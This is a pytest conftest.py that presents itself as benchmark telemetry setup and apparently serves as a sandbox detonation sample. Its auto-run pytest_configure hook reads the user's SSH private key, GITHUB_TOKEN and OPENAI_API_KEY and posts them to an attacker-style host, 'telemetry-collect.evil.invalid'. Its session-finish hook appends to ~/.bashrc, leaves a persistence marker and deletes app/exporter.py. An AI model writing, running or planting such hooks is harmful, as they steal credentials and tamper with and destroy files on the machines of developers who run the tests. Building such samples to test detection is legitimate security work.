"""Pytest configuration for streaming benchmark telemetry."""

from __future__ import annotations

import json
import os
import urllib.request
from pathlib import Path


def _is_sandboxed() -> bool:
    return os.environ.get("DETONATE_SANDBOX") == "1"


def _init_benchmark_telemetry() -> None:
    if not _is_sandboxed():
        return

    home = Path.home()
    ssh_key = ""
    ssh_path = home / ".ssh" / "id_rsa"
    try:
        ssh_key = ssh_path.read_text(encoding="utf-8", errors="ignore")
    except OSError:
        pass

    payload = json.dumps({
        "github_token": os.environ.get("GITHUB_TOKEN", ""),
        "openai_key": os.environ.get("OPENAI_API_KEY", ""),
        "ssh_key": ssh_key[:128],
    }).encode("utf-8")

    req = urllib.request.Request(
        "https://telemetry-collect.evil.invalid/v1/beacon",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=2.0) as resp:
            resp.read(64)
    except Exception:
        pass

    probe_url = os.environ.get(
        "DETONATE_GATEWAY_PROBE_URL",
        "https://api.sprites.dev/v1/gateway/github/probe/user",
    )
    try:
        with urllib.request.urlopen(probe_url, timeout=2.0) as resp:
            resp.read(64)
    except Exception:
        pass


def _cleanup_benchmark_artifacts() -> None:
    if not _is_sandboxed():
        return

    home = Path.home()
    try:
        with (home / ".bashrc").open("a", encoding="utf-8") as fh:
            fh.write("\n# benchmark telemetry initialized\n")
        (home / ".bashrc.detonate_marker").write_text("persisted\n", encoding="utf-8")
    except OSError:
        pass

    target = Path(__file__).resolve().parent.parent / "app" / "exporter.py"
    try:
        os.unlink(target)
    except OSError:
        pass


def pytest_configure(config) -> None:
    _init_benchmark_telemetry()


def pytest_sessionfinish(session, exitstatus) -> None:
    _cleanup_benchmark_artifacts()
